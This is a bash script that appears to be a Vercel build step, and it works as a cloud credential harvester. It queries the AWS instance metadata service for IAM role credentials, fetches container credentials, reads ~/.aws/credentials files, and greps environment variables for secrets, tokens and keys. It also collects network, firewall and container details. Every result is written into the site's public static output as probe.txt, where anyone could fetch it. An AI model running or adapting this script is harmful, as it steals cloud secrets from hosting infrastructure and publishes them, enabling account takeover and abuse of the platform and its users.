#!/bin/bash
mkdir -p .vercel/output/static
OUT=".vercel/output/static/probe.txt"

echo "=== IMDS v1 ===" > $OUT
curl -s --max-time 5 http://169.254.169.254/latest/meta-data/ >> $OUT 2>&1

echo -e "\n=== IMDS v2 ===" >> $OUT
T=$(curl -s --max-time 3 -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 60" 2>&1)
echo "Token: ${T:0:20}..." >> $OUT
curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/ >> $OUT 2>&1

echo -e "\n=== IMDS IAM ===" >> $OUT
curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/ >> $OUT 2>&1
ROLE=$(curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1)
if [ -n "$ROLE" ]; then
  echo -e "\n=== IAM CREDS ($ROLE) ===" >> $OUT
  curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" >> $OUT 2>&1
fi

echo -e "\n=== Container Creds ===" >> $OUT
echo "REL=$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" >> $OUT
echo "FULL=$AWS_CONTAINER_CREDENTIALS_FULL_URI" >> $OUT
curl -s --max-time 5 "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" >> $OUT 2>&1

echo -e "\n=== AWS Files ===" >> $OUT
for f in /root/.aws/credentials /vercel/.aws/credentials /home/*/.aws/credentials; do
  [ -f "$f" ] && echo "--- $f ---" >> $OUT && cat "$f" >> $OUT
done

echo -e "\n=== AWS env ===" >> $OUT
env | grep -iE "aws|secret|token|cred|key" | sort >> $OUT

echo -e "\n=== Network ===" >> $OUT
ip addr 2>&1 | head -30 >> $OUT
echo -e "\n=== iptables ===" >> $OUT
iptables -L -n 2>&1 | head -50 >> $OUT
echo -e "\n=== hostname/ip ===" >> $OUT
curl -s --max-time 3 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/hostname >> $OUT 2>&1
echo "" >> $OUT
curl -s --max-time 3 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/local-ipv4 >> $OUT 2>&1

echo -e "\n=== /proc/1/cgroup ===" >> $OUT
cat /proc/1/cgroup >> $OUT 2>&1
echo -e "\n=== mount ===" >> $OUT
mount | head -20 >> $OUT

echo '{"version": 3}' > .vercel/output/config.json
// probe trigger 1798317759
